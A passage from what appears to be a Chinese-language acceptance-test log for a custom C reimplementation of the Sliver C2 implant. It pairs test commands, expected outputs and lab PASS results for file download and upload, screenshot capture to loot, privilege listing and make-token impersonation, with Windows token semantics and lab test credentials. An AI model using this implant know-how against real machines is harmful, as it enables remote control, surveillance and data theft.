| 6 | `ls C:\Users\Dokey\Desktop`（**目录里要有中文名文件**） | 正常表格，中文名原样显示 | 不再出现 `invalid UTF-8` | |
| 7 | `ls C:/Users/Dokey/Desktop/*.txt` | 只列 `.txt`，**没有 `.` 行** | 过滤生效 | |
| 8 | `ls C:/Users/Dokey/Desktop/w33-ls.txt` | 一行该文件（无 `.` 行） | 文件路径等价于精确过滤 | |
| 9 | `ls C:/NoSuchDir_w33/x.txt` | 明确错误（`ls …: 系统找不到…`） | 有错误文本 | |
| 10 | Linux：`ls /home/dokey/*.log` | 只列 `.log`，无 `.` 行 | 过滤生效 | |

**注意**：控制台会把单个 `\` 当转义吃掉，所以路径建议写 `C:/Users/...`（正斜杠）或 `C:\\Users\\...`（双反斜杠）。

**第三轮（2026-12-11，真机反馈）**：`ls C:/NoSuchDir_w33/x.txt` 曾回 `ls C:/NoSuchDir_w33: 操作成功完成。`
——错误码是上一次成功操作留下的 0。平台层现在失败时记录 `GetLastError()`/`errno`，harness 也加了"错误文本不得是
success 文案"的断言。**这一条需要重新下发植入体再验**（旧二进制里没有修复）。

### ⑩ 验收结果

| 端 | 结论 | 证据摘要（2026-12-11） |
|---|---|---|
| Windows（VM，管理员） | **PASS** | `ls C:/Users/Dokey/Desktop`：15 项、首行 `.` 为 `<dir>`、时间 `+0800`、**中文名 `中文.txt` 与 `奇安信天守安全终端（windows版）` 原样显示**；`*.txt` 过滤 3 项且无 `.` 行；`ls …/w33-ls.txt` 精确命中 1 项；`ls C:/NoSuchDir_w33/x.txt` → `ls C:/NoSuchDir_w33: 系统找不到指定的文件。`；`ls .` 与绝对路径结果一致 |
| Linux（WSL） | **PASS** | `ls /home/dokey/`：35 项、首行 `.`、**owner 列 `1000:1000`**、时间 `+0800`；`ls /home/dokey/*.log` → 1 项且无 `.` 行；`ls /no-such-dir-w33/x.txt` → `ls /no-such-dir-w33: No such file or directory` |

本轮共修 5 处缺陷：`#54` ANSI 名称致 `invalid UTF-8`、`#55` 缺失目录无错误、`#56` 无 glob/过滤、
`#57` 写路径仍走 ANSI（归 upload）、`#58` 错误码为 0 显示"操作成功完成"。

---

## 7. `download`（MSG 7 → 8；控制台入口 `download` / `cat` / `head` / `tail`）

> 这条是**同一个 RPC 的四个控制台入口**：`cat` 用 `RestrictedToFile=true` 取整个文件、`head`/`tail` 用
> `Start`/`Stop`/`MaxBytes`/`MaxLines` 取区间、`download` 落盘。按一个 RPC 验收，四条命令分别给用例。

### ① 会话与前置

`use <ID>`；准备三个文件：小文本（`w33-dl.txt`，3 行）、无换行二进制（`w33-dl.bin`，含 0 字节）、
大文件（`w33-dl-big.bin`，> 7 MiB，用于验证截断提示）。

### ② 技术对照（review 用，官方 `downloadHandler` + `prepareDownload`）

| 项 | 官方 | 我方现状 | 结论 |
|---|---|---|---|
| 目标存在 + 是文件 | 读取 → gzip → `Encoder="gzip"` | 读取原始字节、无 `Encoder`（客户端两种都支持） | 可保留，需在文档写明 |
| `RestrictedToFile` 且目标是目录 | 报错 `cannot complete command because target <path> is a directory` | **没有检查**：`cat <目录>` 会返回 `IsDir=1` 的"成功"响应 | **需修** |
| 目标是目录（非 restricted） | `readMultipleFiles` → tar.gz 递归打包，客户端解包 | 不支持（只回 `IsDir=1`） | **待你定**（见下） |
| glob（`download "<dir>/<pat>"`） | `filepath.Glob(path+filter)`，0 匹配 → `no files match pattern` | 按单文件处理，报"不存在" | **需修** |
| `MaxBytes` | `readSingleFile` 按字节截断 | 支持 | 一致 |
| `MaxLines` | `readSingleFile` 按行截断（`head -n`/`tail -n` 依赖） | **未实现** | **需修** |
| 超过单条消息上限 | 无分块续传（官方同样一条） | 有上限 + **明确截断错误**（`only the first N bytes were sent`） | 我方更明确，保留 |
| `Start`/`Stop` | 支持区间 | 支持 | 一致 |

**计划改动（等你确认后动手）**：① `RestrictedToFile` + 目录 → 官方文案；② 无匹配 → `no files match pattern`；
③ `MaxLines` 按行截断（含 `tail` 的负偏移语义）；④ 目录下载是否做 tar.gz。

### ③ 命令与参数

| # | 控制台输入（原样复制） | 参数说明 |
|---|---|---|
| 1 | `cat w33-dl.txt` | 单参数文件；`RestrictedToFile=true` |
| 2 | `head -n 2 w33-dl.txt` | 取前 2 行（`-n` 行数） |
| 3 | `tail -n 2 w33-dl.txt` | 取末 2 行 |
| 4 | `cat C:/Users/Dokey/Desktop`（**目录**） | 反例：必须报"target … is a directory" |
| 5 | `download w33-dl-big.bin` | 大文件：应给出截断说明（或完整下载，取决于上限） |
| 6 | `cat C:/NoSuchDir_w33/w33-dl.txt` | 反例：明确错误 |

### ④ 验收对照表（Windows）

| # | 控制台输入 | 期望输出 | 判定标准 | 实测（回填） |
|---|---|---|---|---|
| 1 | `cat w33-dl.txt` | 文件三行原样打印 | 内容逐字节一致 | |
| 2 | `head -n 2 w33-dl.txt` | 只前两行 | 行数 = 2 | |
| 3 | `tail -n 2 w33-dl.txt` | 只后两行 | 行数 = 2 且是末尾两行 | |
| 4 | `cat <目录>` | `cannot complete command because target … is a directory` | 有明确错误，不返回目录内容 | |
| 5 | `cat <不存在>` | 明确错误（No such file / 系统找不到） | 有错误文本 | |
| 6 | `download w33-dl-big.bin` | 落盘成功；若超上限要打印"只发了前 N 字节" | 本地文件大小/内容与说明一致 | |

Linux 同 1–6（路径换 `/home/dokey/…`）。

### ⑤ 不允许出现

- `cat <目录>` 返回"成功"或空内容；
- `head -n`/`tail -n` 返回整个文件（说明 `MaxLines` 没生效）；
- 大文件被静默截断而没有说明；
- 不存在路径返回空内容而不是错误。

### ⑥ 不通过时的定位

| 现象 | 先查什么 |
|---|---|
| `head -n` 返回整文件 | `sliver_download_req_decode` 是否解析 `MaxLines`(6) |
| `cat <目录>` 成功 | `RestrictedToFile`(4) 是否被读取与判断 |
| 内容乱码 | `Encoder` 字段（当前我们发原始字节，客户端按 `Encoder==""` 处理） |

### ⑦ 判定

- 1–6 全满足 → `download: PASS`；否则 `download: FAIL <条号> <原文>`。

### ⑧-2 实现与自测（2026-12-11，第二轮）

你第一轮真机测试暴露的问题与修法：

| 现象 | 根因 | 修复 |
|---|---|---|
| `download <目录>` → `No files downloaded` | tar 遍历把「磁盘路径」和「归档前缀」混成一个变量，顶层文件被拼成 `/名字` | root 与 prefix 分开 |
| 下载的 `.tar.gz` 打不开 | ① size/mtime 用 `%llo` 写成十六进制；② 写字节用了 `sliver_buf_put_bytes(buf,0,…)`（会插 protobuf tag）；③ 格式化宽度类型不匹配 | 八进制 + `sliver_buf_append` 原始追加 + 修正类型 |
| `download <不存在>` → `操作成功完成。` / `No error information` | 用 `sliver_fs_is_dir()` 判存在性，它不记录错误码 | 改用 `sliver_fs_stat()`（记录 `GetLastError`/`errno`） |
| `head -n 2` / `head -c 5` 不对 | **控制台语法**：`-n` 是 `--name`（loot 名）、`-c` 是 `--colorize-output` | 正确写法是 `head --lines 2 <file>` / `head --bytes 5 <file>` |

**新增防线**：`tests/unit/test_tar.c`（`test_tar: PASS`）——逐字段校验 ustar 头（名字/typeflag/magic/八进制 size/校验和/两个零块）、按块走完整归档（含子目录）、以及 gzip 往返后归档不变；
harness `downloadEdges` 覆盖：目录 tar.gz 能被 Go `archive/tar` 打开、`MaxLines=+2/-2`、`RestrictedToFile`+目录报错、`*.zzz` 无匹配报错（`injected-config selftest passed`）。

### ⑨-2 更正后的验收单（替换上面的 ③④）

| # | 控制台输入 | 期望输出 | 判定 | 实测 |
|---|---|---|---|---|
| 1 | `cat w33-dl.txt` | 三行原样 | 内容一致 | |
| 2 | `head --lines 2 w33-dl.txt` | 只有前两行 | 行数=2 | |
| 3 | `tail --lines 2 w33-dl.txt` | 只有后两行 | 行数=2 且为末尾两行 | |
| 4 | `head --bytes 5 w33-dl.txt` | 5 字节，无报错 | 长度=5 | |
| 5 | `cat C:/Users/Dokey/Desktop` | `cannot complete command because target … is a directory` | 明确错误 | |
| 6 | `cat C:/NoSuchDir_w33/x.txt` | 明确错误（`系统找不到…` / `No such file or directory`） | 有错误文本，**不是**"操作成功完成" | |
| 7 | `download C:/Users/Dokey/Desktop` | 控制台打印 `Wrote N bytes (M file(s) successfully…)`，本地得到 `.tar.gz`；**解压软件能打开**，里面有桌面上的文件 | 归档可解、文件齐全 | |
| 8 | `download "C:/Users/Dokey/Desktop/*.txt"` | 命中多个 → `.tar.gz`（3 个 txt）；命中**一个** → 直接是那个文件（官方语义） | 与命中数一致 | |

### ⑨-3 验收结果

| 端 | 结论 | 证据摘要（2026-12-11） |
|---|---|---|
| Windows（VM，管理员） | **PASS** | 大目录 → `directory is larger than the 6 MiB per-message limit; download a subdirectory or use a pattern`，**会话不掉线**（随后 `pwd` 正常）；小目录 `w33dir` → `Wrote 2560 bytes (2 files successfully)`，归档可解；`head --bytes 5` → `ABCDE`；此前 `cat`/`head --lines`/`tail --lines`/`cat <目录>` 报错/`cat <不存在>` 报错/`*.txt` 单命中直传 均已通过 |
| Linux（WSL） | **PASS** | 同上（大目录拒绝且会话存活、小目录归档 2560 字节、`head --bytes 5` → `ABCDE`） |

**已知差异（有意保留）**：超大目录我们**提前拒绝并说明原因**，官方是把整目录塞进一条消息、在传输层失败（会话随之断开）。

**转入后续实现（你已确认不计入本条）**：**大文件/大目录下载**需要分块续传或流式，官方协议里没有分块下载，所以这属于自定义扩展而非对齐项，已记入 `105` 的待办。


**目录下载**（`download <目录>`）官方是 tar.gz 递归打包。要不要本轮做？
- 做：多 1～2 轮（需要内置 tar 写出与 gzip；客户端会自动解包）。
- 不做：本轮只做 ①–③，目录下载记为"已知差异"，跟 `upload` 的目录上传一起排。

---

## 8. `upload`（MSG 9 → 10）

### ① 会话与前置

`use <ID>`。准备：`up-1.txt`（内容 `hello-upload`）、`中文-up.txt`、一个**已存在的目录**（Windows
`C:/Users/Dokey/Desktop/w33up`，Linux `/home/dokey/w33up`）、一个**本地目录**（客户端机器上，放 2 个小文件）。

### ② 技术对照（官方 `uploadHandler`）

| 项 | 官方 | 我方（本次改动后） |
|---|---|---|
| 目标不存在 + 文件 | 直接创建 | 同 |
| 目标不存在 + `IsDirectory` | `MkdirAll(path, 0750)` 再解包 | 同（`sliver_fs_mkdirs`） |
| 目标是**已存在目录** + 文件 | 落盘到 `Path + FileName` | 同（`FileName` 字段原来没使用） |
| 已存在文件 + 未带 `Overwrite` | `<path> exists, but the overwrite flag was not set` | 同（原有） |
| `Encoder == "gzip"` | 先解压 | 同（原有） |
| `IsDirectory` | tar.gz 解包，返回 `WrittenFiles`/`UnwriteableFiles` | 同（新写 ustar 解包器，支持 pax/GNU 长名） |
| 解包时成员已存在 | **跳过**（计入 unwriteable），不追加 | 同（原来会追加，导致内容翻倍——本轮修掉） |
| 回包 `Path` | `filepath.Abs(Path)`（绝对路径） | 同（原来回显请求路径） |
| 文件名编码 | UTF-8 路径 | 同（Windows 改 `_wfopen`/`GetFullPathNameW`/`CreateDirectoryW`） |

**自测证据**：`P2 UPLOAD ok`（a.txt 写入 + gzip 负载落成 13 字节明文 + 无 overwrite 被拒），新增
`uploadEdges` 断言覆盖"中文成员名写入后 `ls` 能列出且内容正确""`FileName` 落到已存在目录""tar.gz 目录解包得到 2 个文件"。
Windows msvc + WSL `-Werror` 构建 0 错误，`ctest` 14/14。

### ③ 命令与参数

| # | 控制台输入（原样复制） | 参数说明 |
|---|---|---|
| 1 | `upload up-1.txt C:/Users/Dokey/Desktop/w33up/up-1.txt` | 本地文件 → 远端路径（**需要 `--overwrite` 才会覆盖**） |
| 2 | `upload 中文-up.txt C:/Users/Dokey/Desktop/w33up/中文-up.txt` | 中文名（反例：名变乱码即为失败） |
| 3 | `upload up-1.txt C:/Users/Dokey/Desktop/w33up` | 目标是目录：落成 `w33up/up-1.txt`（`FileName` 生效） |
| 4 | `upload up-1.txt C:/Users/Dokey/Desktop/w33up/up-1.txt`（第二次，不带 `--overwrite`） | 反例：`… exists, but the overwrite flag was not set` |
| 5 | `upload --overwrite up-1.txt C:/Users/Dokey/Desktop/w33up/up-1.txt`（第二次） | 覆盖成功 |
| 6 | `upload <本地目录> C:/Users/Dokey/Desktop/w33up-dir` | 目录上传（客户端打 tar.gz，`IsDirectory`） |

### ④ 验收对照表

| # | 控制台输入 | 期望输出 | 判定 | 实测 |
|---|---|---|---|---|
| 1 | 第 1 条后 `cat C:/Users/Dokey/Desktop/w33up/up-1.txt` | `hello-upload` | 内容一致 | |
| 2 | 第 2 条后 `ls C:/Users/Dokey/Desktop/w33up` | 列表里有 **`中文-up.txt`**（原样，不乱码） | 名字正确 | |
| 3 | 第 3 条 | 控制台报写入成功，`w33up/up-1.txt` 内容正确 | `FileName` 生效 | |
| 4 | 第 4 条 | `… exists, but the overwrite flag was not set` | 明确错误 | |
| 5 | 第 5 条 | 成功，内容仍是 `hello-upload`（不是翻倍） | 覆盖不是追加 | |
| 6 | 第 6 条 | 报告 `N file(s) written`；远端目录里出现那 2 个小文件 | 解包正确 | |
| 7 | 第 6 条再跑一次**不带** `--overwrite` | 报告 `0 file(s) written, 2 file(s) skipped` | 已存在即跳过，不追加 | |

Linux 同 1–7（路径换 `/home/dokey/w33up`）。

### ⑤ 不允许出现

- 中文名变成乱码（`#57` 回归）；
- 目标目录里出现 `upload.bin` 之类的兜底名（说明 `FileName` 没生效）；
- 重复上传后内容翻倍（追加而非覆盖/跳过）；
- 目录上传后远端没有文件、或 `ls` 打不开。

### ⑥ 不通过时的定位

| 现象 | 先查什么 |
|---|---|
| 中文名乱码 | `sliver_fs_fopen`/`abspath` 是否走 W API；跑的是不是新二进制 |
| 落在 `upload.bin` | `UploadReq.FileName`(5) 是否被客户端填了；handler 的目录分支 |
| 内容翻倍 | `sliver_fs_write_chunk` 的 `overwrite` 传参；解包分支是否先判存在 |
| 目录上传 0 文件 | tar 解包器（`sliver_tar_extract`）对 pax/GNU 长名的处理 |

### ⑦ 判定

- 1–7 全满足（Linux 同） → `upload: PASS`；否则 `upload: FAIL <条号> <原文>`。

### ⑧ 验收结果

| 端 | 结论 | 证据摘要（2026-12-11） |
|---|---|---|
| Windows（VM，管理员） | **PASS** | `up-1.txt` 写入 + `cat` 一致；`中文-up.txt` 原样列出且内容正确；目标为目录落成 `w33up/up-1.txt`；无 `--overwrite` 报 `exists, but the overwrite flag was not set`；`--overwrite` 覆盖不翻倍；目录上传 `2 files successfully`；重复上传 `0 files written, 2 files skipped` |
| Linux（WSL） | **PASS** | 同上；另验：目标父目录不存在 → `upload …: write failed (No such file or directory)`（原来是 `No error information`） |

一次复测的教训：首轮 Linux 失败是**目标目录不存在**（官方对普通文件上传也不建父目录，只有 `IsDirectory` 才 `MkdirAll`），植入体行为正确，缺的是错误文本里的 errno。

---

## 9. `mkdir`（MSG 16 → 17）

### ① 会话与前置

`use <ID>`。准备：一个**真实文件**用来当"中间挡路"的反例（Windows `C:/Users/Dokey/Desktop/w33-ls.txt`，
Linux `/home/dokey/sliver-implants/w33up/up-1.txt`）。

### ② 技术对照

| 项 | 官方（`os.MkdirAll`） | 我方（本轮后） |
|---|---|---|
| 父目录不存在 | 一次建完整条路径 | 同（`sliver_fs_mkdirs`） |
| 已存在目录 | 成功（幂等） | 同 |
| 末级/中间级是文件 | 报错并带原因 | 同（记录 `ERROR_ALREADY_EXISTS`/`errno`） |
| 失败文本 | `mkdir <path>: <reason>`，路径完整 | 同（1280 缓冲） |

### ③ 命令与参数 / ④ 对照表

| # | 控制台输入 | 期望输出 | 判定 | 实测 |
|---|---|---|---|---|
| 1 | `mkdir C:/Users/Dokey/Desktop/w33mk/a/b/c` | `[*] …`；`ls …/w33mk/a/b` 里有 `c`（`<dir>`） | 一次建三层 | **PASS** |
| 2 | `mkdir C:/Users/Dokey/Desktop/w33mk`（已存在） | 成功 | 幂等 | **PASS** |
| 3 | `mkdir C:/Users/Dokey/Desktop/w33mk/a/b/c`（再建） | 成功 | 幂等 | **PASS** |
| 4 | `mkdir C:/Users/Dokey/Desktop/w33-ls.txt/x`（中间是真实文件） | 明确错误且路径完整：`系统找不到指定的路径。` | 与 Go `MkdirAll` 同情形文案一致 | **PASS** |
| 5 | Linux：`mkdir /home/dokey/w33mk/a/b/c` + `ls` | 同 1 | 一次建三层 | **PASS** |
| 6 | Linux：`mkdir …/up-1.txt/x`（真实文件） | `Not a directory` | 与 Go 一致 | **PASS** |

### ⑦ 判定

- 1–6 全满足 → `mkdir: PASS`；否则 `mkdir: FAIL <条号> <原文>`。

### ⑧ 验收结果

| 端 | 结论 | 证据摘要（2026-12-11） |
|---|---|---|
| Windows（VM，管理员） | **PASS** | 一次建三层 `a/b/c`；重复建、建已存在目录都成功；`mkdir …/w33-ls.txt/x` → `系统找不到指定的路径。` |
| Linux（WSL） | **PASS** | 同上；`mkdir …/up-1.txt/x` → `Not a directory` |

**单子写错一次的记录**：首轮"第 4 条"用的 `w33-up-1.txt` 在桌面上并不是文件，`MkdirAll` 正确地把它连同 `x`
一起建成了目录；换成真实文件后两端都按预期报错。

---

## 10. `rm`（MSG 14 → 15）

### ① 会话与前置

`use <ID>`。准备 `rmtest/`（含一个文件）。**卷根用例一律用正斜杠写 `C:/`**：控制台会吃掉单个 `\`，
`C:\` 到达植入体时是 `C:`，而 Windows 的 `C:` 指"该盘的当前目录"。

### ② 技术对照

| 项 | 官方（`rmHandler`） | 我方（本轮后） |
|---|---|---|
| 回包 `Rm.Path` | `filepath.Abs(Path)` | 同（原来回请求字符串） |
| 失败文本 | `remove <path>: <reason>` | 同（原来前缀是 `rm`，且路径被截断到约 85 字节） |
| 卷根 + 无 `Force` | 纯文本 `cowardly refusing to remove volume root without force`（无路径前缀） | 同 |
| **`C:` 别名** | 官方会把它解析成"当前目录"并尝试删除 | **我方拒绝**（与卷根同文案）——有意差异，见 `97 #74` |
| 非空目录 + 无 `Recursive` | 报错 | 同 |

### ③ 命令与参数 / ④ 对照表

| # | 控制台输入 | 期望输出 | 判定 | 实测 |
|---|---|---|---|---|
| 1 | `rm <目录>/a.txt` | 成功 | 控制台报删除 | **PASS** |
| 2 | `rm <非空目录>` | `remove …: 目录不是空的。` / `Directory not empty` | 有原因、路径完整 | **PASS** |
| 3 | `rm -r <目录>` 然后 `ls` | 成功，`ls` 看不到 | 递归删除 | **PASS** |
| 4 | `rm C:/NoSuchDir_w33/x.txt` | `remove …: 系统找不到指定的文件。` | 完整路径 | **PASS**（Linux 侧同样通过） |
| 5 | `rm "C:/"` | `cowardly refusing to remove volume root without force` | 被拒绝、无前缀 | **PASS** |
| 6 | Linux：`rm /` | 同上 | 被拒绝 | **PASS** |

### ⑧ 验收结果

双端 **PASS**（2026-12-11）。过程中的一次事故：单子上写了 `rm C:\`，控制台吃掉反斜杠后变成 `rm C:`，
植入体按 Windows 语义去删了"当前目录"（桌面，因占用失败）。官方行为相同，但我方**加了一道保护**：
`X:` 形式直接按卷根拒绝（`97 #74`）。

---

## 11. `cp` / `mv`（MSG 127→128 / 98→99）

| 项 | 官方 | 我方（本轮后） |
|---|---|---|
| 回包 `Src`/`Dst` | 回请求原字符串 | 同（已核对：`rm` 回绝对路径，`cp`/`mv` 不回，这是官方行为） |
| 文件复制 | `os.Open`+`io.Copy`，源保留 | 同 |
| `mv` | `os.Rename`，源消失 | 同 |
| 失败文本 | 带原因 | `cp <src> -> <dst>: <reason>` 保留我方格式，**两条路径完整**（原来各截断到约 63 字节） |

**验收结果（2026-12-11，双端 PASS）**：`cp` 成功后源保留、`ls` 大小一致；`mv` 后源消失；
`cp /NoSuchDir_w33/x.txt …` → `cp C:/NoSuchDir_w33/x.txt -> C:/Users/Dokey/Desktop/cp/y.txt: 系统找不到指定的路径。`
（Linux：`No such file or directory`），`mv` 同。

---

## 12. `chmod`（MSG 109 → 110）

> **语法（核对自 `client/command/filesystem/chmod.go`）**：`chmod <path> <octal-mode>` —— **路径在前**。
> 写反时植入体回 `chmod: cannot parse the request (usage: chmod <path> <mode>)`。

| 项 | 官方（`os.Chmod`） | 我方（本轮后） |
|---|---|---|
| Windows 语义 | 只有写位映射到 `FILE_ATTRIBUTE_READONLY` | 同（原来完全空转） |
| POSIX | `chmod(2)` + `Recursive` | 同（本轮补：失败记录 `errno`、接受 `0644`/`0o644`/`0x1a4`/十进制） |
| 参数写反 | 平台层报 `stat 0644: …` | 明确 usage 提示 |
| 路径编码（Windows） | UTF-8 | `SetFileAttributesW` |

**验收结果（2026-12-11，双端 PASS）**：`chmod <path> 0444` 后 `ls` 显示 `-r--r--r--`、`upload --overwrite` 被拒
（`拒绝访问。`）；改回 `0644` 后 `-rw-rw-rw-` 且写入成功；不存在的路径报完整路径 + 原因；Linux 侧权限位真实变化。

---

## 13. `chown`（MSG 111 → 112）

> **语法（核对自 `client/command/filesystem/chown.go`，`ExactArgs(3)`）**：`chown <path> <uid> <gid> [--recursive]`

| 项 | 官方 | 我方 |
|---|---|---|
| Windows 注册 | 官方 Windows 侧没有 `chownHandler`（收到回"未知消息类型"） | **有意更强**：账号名 → SID → `SetNamedSecurityInfo`（需 `SeRestorePrivilege`），失败报平台错误 |
| `--recursive` | 遍历整棵树 | 本轮补上：逐项 chown + 失败计数 |
| 错误文本 | 平台错误原文 | `chown: cannot change the owner/group (<tag> N)`；递归时 `… N item(s) could not be changed (<tag> N)`，tag 按平台是 `win32`/`errno` |

**验收结果（2026-12-11，双端 PASS）**：非递归 6 例（自改成功、不存在账号 `win32 1332`、系统文件 `win32 5`、Linux `errno 1`、数字 uid）；
递归 3 例（成功、失败计数 3 项、tag 正确）。

---

## 14. `chtimes`（MSG 113 → 114）

> **语法（核对自 `client/command/filesystem/chtimes.go`，`ExactArgs(3)`）**：
> `chtimes <path> <atime> <mtime> [--unix|--unix-ms|--rfc3339|--rfc1123]`。
> **时间格式由客户端解析后下发 unix 秒**，植入体不做解析。
> 注意：不带格式 flag 时用默认 layout `2006-01-02 15:04:05`，`time.Parse` 按 **UTC** 解释，
> 所以在 UTC+8 的靶机上会显示成 +8 小时（例如输入 `03:04:05` 显示 `11:04:05 +0800`）——这是客户端行为，不是缺陷。

| 项 | 官方（`os.Chtimes`） | 我方（本轮后） |
|---|---|---|
| Windows 时间写入 | `SetFileTime`（100ns） | 同（`CreateFileW` + `SetFileTime`，1601..9999 范围检查） |
| Windows 路径 | UTF-8 | **已修**：原来 `CreateFileA`，中文名文件改时间会失败 |
| 越界时间 | 报错 | **已修**：越界时记录 `ERROR_INVALID_PARAMETER`（原来只 return -1，控制台显示旧原因） |
| 失败文本 | `chtimes <path>: <reason>`，路径完整 | **已修**：1280 缓冲，完整路径 |
| POSIX | `utime(2)` 秒级 | 同 |

**验收结果（2026-12-12，双端 PASS）**：
`--unix 1600000000` → `2020-09-13 20:26:40 +0800`；atime/mtime 可分别设置（`1700000000` → `2023-11-15 06:13:20 +0800`）；
默认 layout 按 UTC 解析（`2020-01-02 03:04:05` → 显示 `11:04:05 +0800`）；
`中文.txt` / `中文-up.txt` 都能改时间；不存在的路径回完整路径 + `系统找不到指定的路径。` / `No such file or directory`。

---

## 15. `screenshot`（MSG 47 → 48）

> **语法与落盘（核对自 `client/command/screenshot/screenshot.go`）**：
> | 输入 | 落盘到 |
> |---|---|
> | `screenshot` | **控制台本机**临时目录（`os.CreateTemp`） |
> | `screenshot --save <路径>` | **控制台本机**的该路径（不是靶机！本机目录不存在就会报 `cannot find the path`） |
> | `screenshot --loot [-n 名字]` | 进服务端 loot 库，`loot` 可列出/下载 |

| 项 | 官方 | 我方 |
|---|---|---|
| 抓取范围 | `screen.Screenshot()`（JUCE，主屏） | **虚拟桌面**（`SM_X/Y/CXVIRTUALSCREEN`，多显示器拼一张）——有意更强 |
| 格式 | PNG | PNG（WIC） |
| Linux | X11 实现 | POSIX 侧明确 `screenshot: unsupported on this platform`（WSL 无 X11） |
| **超限保护** | 无（大屏 PNG 超帧上限会把会话撑断） | **本轮新增**：超 6 MiB 自动减半重抓（1/2…1/8），仍超才报错 |

**验收结果（2026-12-12，双端 PASS）**：默认截屏内容正确且实时（711 KiB / 516 KiB / 689 KiB）；
`--loot` 连续 4 次全部进 loot 并能列出（712–722 KiB），会话未掉线；`--save` 指向**本机不存在**的目录时报
`cannot find the path specified`（客户端行为），指向本机相对名时写出；Linux 明确报错且 `ping` 正常、无卡顿。

---

## 16. `whoami`（MSG 100 → 101，外加注册字段）

控制台的 `whoami`（`client/command/info/info.go`）由两部分组成：
1. `Logon ID: <session.Username>` —— 来自**注册消息**；
2. 仅 Windows：再发 `CurrentTokenOwner`（100/101）打印 `Current Token ID: <令牌属主>`。

> **显示差异（官方如此，容易误判）**：`sessions` 表格会**剥掉 `HOSTNAME\` 前缀**再显示
> （`client/command/sessions/sessions.go:200`：`strings.TrimPrefix(session.Username, session.Hostname+"\\")`），
> 而 `whoami` 打印原始值。所以 Windows 上 `sessions` 显示 `Dokey`、`whoami` 显示 `DESKTOP-X\Dokey` 是**正确**的。

| 项 | 官方 | 我方（本轮后） |
|---|---|---|
| 注册 Username（Windows） | `DOMAIN\user` | `USERDOMAIN\USERNAME`，无环境变量时用令牌 SID 解析（原为裸 `USERNAME`） |
| 注册 Username（POSIX） | `os/user.Current()`（passwd 名） | `getpwuid(geteuid())`，退回 `$USER`/`$LOGNAME`，再退回数字 uid（原为环境变量） |
| `Current Token ID` | 令牌属主 SID → `DOMAIN\user`，随 `make-token`/`rev2self` 变化 | 一致（`sliver_token_owner`） |

**验收结果（2026-12-12，双端 PASS）**：Windows `whoami` → `Logon ID: DESKTOP-MD1B0D6\Dokey` +
`Current Token ID: DESKTOP-MD1B0D6\Dokey`；`sessions` 按官方规则显示 `Dokey`；Linux `sessions` 为 `dokey`，
`whoami` 只有一行 `Logon ID: dokey`。

**顺带修的构建问题**：`src/platform/posix/net.c` 用了 `getpwuid`/`struct passwd`/`geteuid` 却没有 `<pwd.h>`/`<unistd.h>`，
glibc 的 WSL 构建靠间接包含侥幸通过，**musl（zig 交叉编译）直接失败**；同时清掉了 9 个文件的 `-Wnewline-eof` 警告。

---

## 17. `getprivs`（MSG 87 → 87，Windows 专属）

> 客户端在非 Windows 上直接拦：`Command only supported on Windows.`（不发请求）。

| 项 | 官方（`priv.GetPrivs`） | 我方（本轮后） |
|---|---|---|
| 权限名 | `LookupPrivilegeNameW` | `LookupPrivilegeNameA` + 已知 LUID 兜底表（名称均为 ASCII） |
| **权限描述** | `LookupPrivilegeDisplayNameW`（**随系统语言本地化**） | 同（本轮新增），失败退回内置英文表 |
| 属性位 | Enabled / EnabledByDefault / Removed / UsedForAccess | 前三个实现；`UsedForAccess` 未实现（客户端少显示一个角标，已知差异） |
| 完整性级别 | Untrusted/Low/Medium/High/System | 同 |
| 进程名/PID | 当前可执行文件 basename + PID | 同（PID 与 `sessions` 一致） |

**验收结果（2026-12-12，Windows PASS）**：`Privilege Information for PRIME_CONSENT.exe (PID: 4020)`、
`Process Integrity Level: Medium`、5 行权限且 `Description` 为中文（`关闭系统`、`绕过遍历检查`、
`从扩展坞上取下计算机`、`增加进程工作集`、`更改时区`），`SeChangeNotifyPrivilege` 显示
`Enabled, Enabled by Default`，**会话不掉线**。Linux 无此功能，客户端自拦，记为 PASS。

**本轮修掉的崩溃**：`LookupPrivilegeDisplayNameW` 的第 5 个参数是 `LPDWORD`（4 字节），代码里传了
`LANGID*`（2 字节）→ API 写 4 字节覆盖栈帧 → 植入体在管理员令牌下**瞬间退出**（Low IL 的 harness 恰好
不影响）。编译器其实给了 `C4133` 警告，被当作"良性"忽略了——教训：**新出现的 C4133/C4172 这类"类型不兼容"
警告一律按错误处理**。

---

## 18. `rev2self`（31→31）与 `make-token` 的 provider 修正

### `rev2self`

| 项 | 官方 | 我方 |
|---|---|---|
| 语义 | 清 `CurrentToken` + `RevertToSelf()` | `RevertToSelf()`（身份直接取自线程令牌） |
| 未模拟时 | `RevertToSelf()` 返回 TRUE → **成功（no-op）** | 同 |
| 失败文案 | 系统错误原文 | `rev2self: RevertToSelf failed (win32 N)`（本轮补） |

**验收（2026-12-12，Windows PASS）**：`rev2self` → `Back to self...`，随后 `whoami` 身份不变；Linux 上无效（与官方一致）。

### `make-token`：provider 必须跟着 logon type 走

`make-token -u Dokey -p 123465.` 原报 `Win32 1367`（登录类型未被授予）。根因是 provider：
官方 `priv.MakeToken` 对 **`LOGON32_LOGON_NEW_CREDENTIALS` 用 `LOGON32_PROVIDER_WINNT50`**，其它类型用
`LOGON32_PROVIDER_DEFAULT`；我方一律用 DEFAULT，所以默认类型（NEW_CREDENTIALS）必然失败。

修正后真机结果：`Successfully impersonated \Dokey`；`-T LOGON_INTERACTIVE` 同样成功。

**两个必须记住的 Windows 语义（官方与我们一样，不是缺陷）**：
1. **`LOGON_NEW_CREDENTIALS` 不会改变本地身份**——它只为**出网**网络访问建立凭据，`whoami` 仍显示原账号；
   要看本地身份变化必须 `-T LOGON_INTERACTIVE`（或其它需要真实校验证书的类型）。
2. **`LOGON_NEW_CREDENTIALS` 不校验密码**：Windows 只保存凭据不验证，所以错误密码也会"成功"；
   要验密码必须用 `LOGON_INTERACTIVE`。

**补验（2026-12-12，Windows PASS）**——用 `-T LOGON_INTERACTIVE` 才能看到本地身份与密码校验：
`make-token -u slivertest -p P@ssw0rd! -T LOGON_INTERACTIVE` → `Current Token ID: DESKTOP-MD1B0D6\slivertest`；
`rev2self` → 回到 `DESKTOP-MD1B0D6\Dokey`；`make-token -u slivertest -p wrongpass -T LOGON_INTERACTIVE` →
`make-token: LogonUser failed (Win32 1326 = bad user name or password)`。

---

## 19. `impersonate`（MSG 26 → 27，Windows 专属）

| 项 | 官方（`priv.Impersonate`） | 我方 | 结论 |
|---|---|---|---|
| 参数 | `impersonate <username>` | 同 | 一致 |
